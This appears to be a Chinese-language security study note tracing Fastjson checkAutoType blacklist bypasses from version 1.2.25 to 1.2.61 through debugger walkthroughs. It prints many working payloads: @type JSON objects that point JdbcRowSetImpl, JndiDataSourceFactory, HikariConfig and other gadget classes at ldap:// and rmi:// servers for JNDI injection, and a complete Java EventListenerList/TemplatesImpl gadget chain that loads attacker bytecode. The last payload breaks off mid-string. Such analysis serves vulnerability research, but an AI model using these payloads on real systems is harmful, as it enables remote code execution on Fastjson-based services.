+ <font style="color:rgb(80, 80, 92);">断点下在 </font>`<font style="color:rgb(83, 83, 96);">ParseConfig</font>`<font style="color:rgb(80, 80, 92);"> 的 </font>`<font style="color:rgb(83, 83, 96);">checkAutoType()</font>`<font style="color:rgb(80, 80, 92);"> 方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775732672712-244cc9de-d555-42e6-b42d-e834291ee4a8.png)

F8走到这里，就是我们之前说的黑名单，这里会循环判断我们的@type 类是否在黑名单里

Lcom.sun.rowset.JdbcRowSetImpl;不是一个类，所以这里就不会被检测到

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775732839653-357d3a19-f2bd-4533-bb8c-94d3fc91790c.png)

继续往下走，走到loadClass方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775732965456-03b7ebdb-a74c-4ae2-9e47-3f2f4fe88fc7.png)

跟进去，这段逻辑就是为什么我们可以绕过的原因

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775733060364-480a0a33-bbcc-488d-b9d6-d8d4d0560273.png)

<font style="color:rgb(80, 80, 92);">意思是，如果我们这个类的起始是 </font>`<font style="color:rgb(83, 83, 96);">L</font>`<font style="color:rgb(80, 80, 92);">，结尾是 </font>`<font style="color:rgb(83, 83, 96);">;</font>`<font style="color:rgb(80, 80, 92);">，就把这两个家伙给干掉，变成空白，所以这里返回过来的就是 </font>`<font style="color:rgb(83, 83, 96);">com.sun.rowset.JdbcRowSetImpl</font>`<font style="color:rgb(80, 80, 92);"> 了</font>

<font style="color:rgb(80, 80, 92);">这样子我们在绕过黑名单检测后就可以把利用这个类了</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775733225691-ea363b9a-5bc6-4312-b694-e17df82ab373.png)



## 1.2.25 - 1.2.43
payload

```java
{
	"@type":"[com.sun.rowset.JdbcRowSetImpl"[{,
	"dataSourceName":"ldap://localhost:1389/Exploit",
	"autoCommit":true
}
```

调试分析一下

可以看到我们现在的类名是：[com.sun.rowset.JdbcRowSetImpl

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775734227046-c28669be-e9f2-46f9-aa8e-46421f893afe.png)

这块会直接过滤以“LL”开头的类名

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775734439376-e1655da2-86a6-4498-9133-b6fe373e1f6f.png)

但我们现在的类名是以‘[’开头，自然是能绕过校验和黑名单检测的

继续往下走，走到loadClass中

这里会判断类名是否是以”[“开头的，如果是则会截取"["后的类名，并返回该类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735037265-90bfaac1-7522-4899-9672-1bf6c721dfb6.png)

这样就能成功绕过checkAutoType的检查

继续往下走，进入deserialze反序列化方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735326317-3db4d056-8cc9-48b4-b890-75fc5de7c698.png)这里会调用parseArray方法去解析数组内容，跟进

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735404068-c185fc9f-7cac-4974-8e41-a06ade682b18.png)

方法会判断后面的内容<font style="color:rgb(80, 80, 92);">是否为”</font>`<font style="color:rgb(83, 83, 96);">[</font>`<font style="color:rgb(80, 80, 92);">“、”</font>`<font style="color:rgb(83, 83, 96);">{</font>`<font style="color:rgb(80, 80, 92);">“等</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735535991-9d33c663-b1f6-43fc-b44b-a7f04a7de70f.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735629734-0b15e72e-55fe-48a8-8514-5e9dae0fd3c9.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735719091-f360331d-9416-40d9-8268-90972a71691d.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735726264-0bbbc87c-0a83-4c85-bd46-430d411b2d43.png)

所以我们需要修改下payload，加上[ 和 {

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735756741-1a158255-1985-4c16-b811-69a3d1969aa0.png)

满足这些条件后就可以成功反序列化了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775735955834-77529183-3179-4f22-b311-dbf787efc383.png)



## 1.2.25 - 1.2.45
1.2.43网上的Bypass用的不在是jdbcRowSetImpl了，且需要目标服务端存在mybatis的jar包，版本需为3.x.x<3.5.0

```java
        <dependency>
            <groupId>org.mybatis</groupId>
            <artifactId>mybatis</artifactId>
            <version>3.4.0</version>
        </dependency>
```

先给出payload

```java
{
	"@type":"org.apache.ibatis.datasource.jndi.JndiDataSourceFactory",
	"properties":
	{
		"data_source":"ldap://localhost:1389/Exploit"
	}
}
```

这个类可以绕过hash黑名单，但在1.2.46版本被加入黑名单

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775737238995-0ba2f5bc-86c5-4856-9ca8-b6349f42f97a.png)

---

调试分析一下

进行查看checkAutoType方法，此处对类名开头进行了校验，过滤了“[”

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775737368529-69bb7e2c-31b1-435c-8272-c519f9bd793a.png)

由于我们的<font style="color:rgb(80, 80, 92);">org.apache.ibatis.datasource.jndi.JndiDataSourceFactory不在黑名单中，所以绕过了检测</font>

<font style="color:rgb(80, 80, 92);">继续往下走，看看为什么这个类会触发恶意执行</font>

<font style="color:rgb(80, 80, 92);">我们来查看一下</font><font style="color:rgb(83, 83, 96);background-color:rgb(242, 242, 242);">JndiDataSourceFactory类</font>

此类中有一个setter方法，并且满足我们FastJason调用setter方法的要求

<font style="color:rgb(80, 80, 92);">在此处下个断点，调试分析一下</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775737905711-e63d483b-5565-4fd9-b287-3f2dc9f2e92d.png)

可以看到这里会获取properties属性中data_source的值，并调用lookup方法。这块就是我们数学的JNDI注入了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775738007311-ebd9f557-ff9d-41d7-919d-8922e9f71d9d.png)



## 1.2.25 - 1.2.47
新版本的绕过用的还是jdbcRowSetImpl这条利用链，并且无需开启AutoTypeSupport

绕过的大体思路就是通过java.lang.Class将jdbcRowSetImpl类加载到Map缓存中，从而绕过checkAutoType的检测。

+ <font style="color:rgb(80, 80, 92);">1.2.25-1.2.32版本：未开启AutoTypeSupport时能成功利用，开启AutoTypeSupport反而不能成功触发；</font>
+ <font style="color:rgb(80, 80, 92);">1.2.33-1.2.47版本：无论是否开启AutoTypeSupport，都能成功利用；</font>

```java
{
  "a": {
    "@type": "java.lang.Class",
    "val": "com.sun.rowset.JdbcRowSetImpl"
  },
  "b": {
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://localhost:1234/Rce",
    "autoCommit": true
  }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775802942233-8a11ce0a-25f5-484b-b743-a39310acc824.png)

---

<font style="color:rgb(80, 80, 92);">在调用</font>`<font style="color:rgb(83, 83, 96);">DefaultJSONParser.parserObject()</font>`<font style="color:rgb(80, 80, 92);">函数时，其会对JSON数据进行循环遍历扫描解析，并进行checkAutoType检测</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775803224760-0a6e37a3-0cab-495e-b84b-a9b07fee1b94.png)

<font style="color:rgb(80, 80, 92);">第一次检测java.lang.Class，由于没有开启AutoTypeSupport，所以不会进行黑白名单检测</font>

之后被findClass找到再返回

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775803374718-1ef4ea60-d671-4c31-a29c-c57870aa0db6.png)

继续往下调试，进入反序列化逻辑中

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775804002437-b302b4fd-5a25-4c0b-adf5-5d04c097fb2e.png)

这里会判断键是否为val，如果是则提取val键对应的值赋给objVal变量

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775804202610-6f5a1131-511e-4eaa-ba7a-4b47e63a475c.png)

再讲objVal赋值给strVal

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775804251145-a41e17c9-578f-4e47-8558-1439633465a8.png)

判断clazz是否是Class，如果是则调用`<font style="color:rgb(83, 83, 96);">TypeUtils.loadClass()</font>`<font style="color:rgb(80, 80, 92);">加载strVal变量值指向的类：</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775804332443-5b6ebb9c-a8e9-422b-9269-7f035c984a0d.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775804348639-54db5913-f356-4351-8858-905cd8967e27.png)

这里加载完成后会将其缓存到Map中

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775804414291-892eef0b-4670-4624-a268-d5bac91f89e4.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775804715007-b9b6a9ba-5991-454f-b1cd-df323838a289.png)

继续往下，开始扫描第二部分的JSON数据

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775804864829-8fb5e5b5-7a2d-49d6-96a5-7663b31e1de6.png)

由于前一次扫描已经将<font style="color:rgb(80, 80, 92);">com.sun.rowset.JdbcRowSetImpl缓存到Map中了，所以这里可以直接通过</font><font style="color:rgb(83, 83, 96);background-color:rgb(242, 242, 242);">TypeUtils.getClassFromMapping()获取到缓存的类</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775805022399-dbdabe9d-9214-4ac6-ae6a-f7af6d6b7e32.png)

之后进入判断clazz是否为空后直接return返回，从而绕过了checkAutoType的检测

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1775805101961-ed3a0c21-c070-48b8-aacd-84d376e93521.png)



## 1.2.24 - 1.2.48
### EventListenerList链
```java
package moon5.fun.chain1;

import com.alibaba.fastjson.JSONArray;
import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;

import javax.swing.event.EventListenerList;
import javax.swing.undo.UndoManager;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.Vector;

public class EventListenerListBypass {

    public static void main(String[] args) throws Exception{

        TemplatesImpl templates = new TemplatesImpl();
        setValue(templates, "_name", "1");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());
        JavaClass calc = new ClassParser(Rce.class.getResourceAsStream("Rce.class"), "Rce").parse();
        setValue(templates, "_bytecodes", new byte[][] {calc.getBytes()});
        JSONArray jsonArray = new JSONArray();
        jsonArray.add(templates);
        EventListenerList eventListenerList = getEventListenerList(jsonArray);
        String payload = serialize(eventListenerList);
        unSerialize(payload);

    }

    private static EventListenerList getEventListenerList(Object obj) throws Exception {
        EventListenerList list = new EventListenerList();
        //创建一个UndoManager对象
        UndoManager undoManager = new UndoManager();
        //反射获取UndoManager对象中的edits属性,一个集合Vector集合
        Field field = undoManager.getClass().getSuperclass().getDeclaredField("edits");
        field.setAccessible(true);
        Vector vector = (Vector) field.get(undoManager);
        //将恶意对象放入集合中
        vector.add(obj);
        //将EventListenerList中的监听集合修改成我们的恶意集合，EventListenerList最终会去操作这个集合
        setValue(list, "listenerList", new Object[] {Class.class, undoManager});
        return  list;
    }

    private static void setValue(Object obj, String fieldName, Object value) throws Exception{
        Class<?> clazz = obj.getClass();
        Field field = clazz.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    private static String serialize(Object o) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bos);
        os.writeObject(o);
        os.flush();
        os.close();
        return Base64.getEncoder().encodeToString(bos.toByteArray());
    }

    private static void unSerialize(String payload) throws Exception {
        ByteArrayInputStream bis = new ByteArrayInputStream(Base64.getDecoder().decode(payload));
        ObjectInputStream ois = new ObjectInputStream(bis);
        ois.readObject();
    }

}

```



## 1.2.5 - 1.2.59
需要开启AutoTypeSupport

```java
{"@type":"com.zaxxer.hikari.HikariConfig","metricRegistry":"ldap://localhost:1389/Exploit"}
{"@type":"com.zaxxer.hikari.HikariConfig","healthCheckRegistry":"ldap://localhost:1389/Exploit"}
```

## 1.2.5 - 1.2.60
需要开启AutoTypeSupport

```java
{"@type":"oracle.jdbc.connector.OracleManagedConnectionFactory","xaDataSourceName":"rmi://10.10.20.166:1099/ExportObject"}

{"@type":"org.apache.commons.configuration.JNDIConfiguration","prefix":"ldap://10.10.20.166:1389/ExportObject"}
```

## 1.2.5 - 1.2.61
```java
{"@type":"org.apache.commons.proxy.provider.remoting.SessionBeanProvider","jndiName":"ldap://localhost:1389/Exploi
```
